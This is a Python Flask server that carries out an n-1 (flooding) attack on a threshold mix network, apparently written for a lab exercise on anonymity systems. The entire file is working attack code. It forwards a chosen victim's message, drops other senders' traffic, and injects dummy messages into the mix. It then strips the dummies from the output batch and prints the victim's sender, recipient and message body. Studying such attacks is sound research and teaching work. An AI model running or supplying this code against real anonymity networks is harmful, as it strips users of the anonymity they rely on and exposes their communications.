from flask import Flask, jsonify, request
import argparse
import json
import socket
import threading
import time
import uuid

app = Flask(__name__)

# Used for testing
DEFAULT_HOST = "127.0.0.1"
DEFAULT_PORT = 8080

class AttackState:
    def __init__(self, victim: str, threshold: int, mix_host: str, mix_port: int):
        self.victim = victim
        self.threshold = threshold
        self.mix_host = mix_host
        self.mix_port = mix_port

        self.lock = threading.Lock()
        self.victim_seen = False
        self.flooded = False
        self.suppressed = 0
        self.dummy_bodies: set[str] = set()


state: AttackState | None = None


def send_dummy_to_mix(mix_host: str, mix_port: int, idx: int, body: str) -> None:
    """Open a fresh TCP connection to the mix, send one dummy, wait for ok, close."""
    dummy_msg = {
        "type": "send",
        "from": f"_d{idx}",
        "to": f"_d{idx}",
        "body": body,
    }
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.connect((mix_host, mix_port))
        sock.sendall((json.dumps(dummy_msg) + "\n").encode())
        data = b""
        while b"\n" not in data:
            chunk = sock.recv(4096)
            if not chunk:
                break
            data += chunk


def flood_watcher() -> None:
    """Periodically check if the victim was forwarded; if so, inject N-1 dummies."""
    while True:
        time.sleep(0.25)
        assert state is not None

        with state.lock:
            should_flood = state.victim_seen and not state.flooded
            if should_flood:
                state.flooded = True
                dummies_to_send = []
                for i in range(state.threshold - 1):
                    body = f"__dummy_{i:04d}__{uuid.uuid4().hex[:8]}__"
                    # Record bodies BEFORE sending so /batch immediately recognizes them
                    state.dummy_bodies.add(body)
                    dummies_to_send.append((i, body))

        if should_flood:
            print(f"[ATTACK] Victim seen! Flooding mix with {len(dummies_to_send)} dummies...")
            for idx, body in dummies_to_send:
                send_dummy_to_mix(state.mix_host, state.mix_port, idx, body)
                print(f"[ATTACK] Sent dummy {idx + 1}/{len(dummies_to_send)}")


@app.route("/", methods=["GET"])
def home():
    return "Attack Server Up and Running"


@app.route("/message", methods=["POST"])
def handle_message():
    assert state is not None
    msg = request.get_json(force=True)
    sender = msg.get("from", "")

    with state.lock:
        if sender.lower() == state.victim.lower() and not state.flooded:
            state.victim_seen = True
            print(f"[ATTACK] Intercepted VICTIM ({sender}) -> FORWARD")
            return jsonify({"action": "forward"})

        if state.flooded:
            print(f"[ATTACK] Post-flood message from {sender} -> FORWARD")
            return jsonify({"action": "forward"})

        state.suppressed += 1
        print(f"[ATTACK] Suppressed non-victim ({sender}) [total dropped: {state.suppressed}] -> DROP")
        return jsonify({"action": "drop"})


@app.route("/batch", methods=["POST"])
def handle_batch():
    assert state is not None
    payload = request.get_json(force=True)
    batch_num = payload.get("batch_number", "?")
    messages = payload.get("messages", [])

    with state.lock:
        real_messages = [m for m in messages if m.get("body") not in state.dummy_bodies]
        dummy_count = len(messages) - len(real_messages)
        suppressed = state.suppressed

    print("\n" + "=" * 60)
    print(f"ATTACK RESULT (Batch #{batch_num})")
    print(f"  Total in batch : {len(messages)}")
    print(f"  Dummies removed: {dummy_count}")
    print(f"  Honest dropped : {suppressed}")
    if len(real_messages) == 1:
        v = real_messages[0]
        print(f"  VICTIM ISOLATED: from={v.get('from')!r} -> to={v.get('to')!r} | body={v.get('body')!r}")
    else:
        print(f"  Remaining non-dummy messages ({len(real_messages)}): {real_messages}")
    print("=" * 60 + "\n")

    return jsonify({"status": "ok"})


def main() -> None:
    global state
    parser = argparse.ArgumentParser(description="N-1 Attack HTTP Server")
    parser.add_argument("--victim", required=True, help="Name of victim to isolate")
    parser.add_argument("--threshold", type=int, default=5, help="Mix threshold N")
    parser.add_argument("--mix-host", default="127.0.0.1")
    parser.add_argument("--mix-port", type=int, default=9000)
    parser.add_argument("--host", default="127.0.0.1")
    parser.add_argument("--port", type=int, default=8080)
    args = parser.parse_args()

    state = AttackState(args.victim, args.threshold, args.mix_host, args.mix_port)

    watcher = threading.Thread(target=flood_watcher, daemon=True)
    watcher.start()

    print(f"[ATTACK] Targeting victim={args.victim!r} (threshold={args.threshold})")
    app.run(host=args.host, port=args.port, debug=False, use_reloader=False)


if __name__ == "__main__":
    main()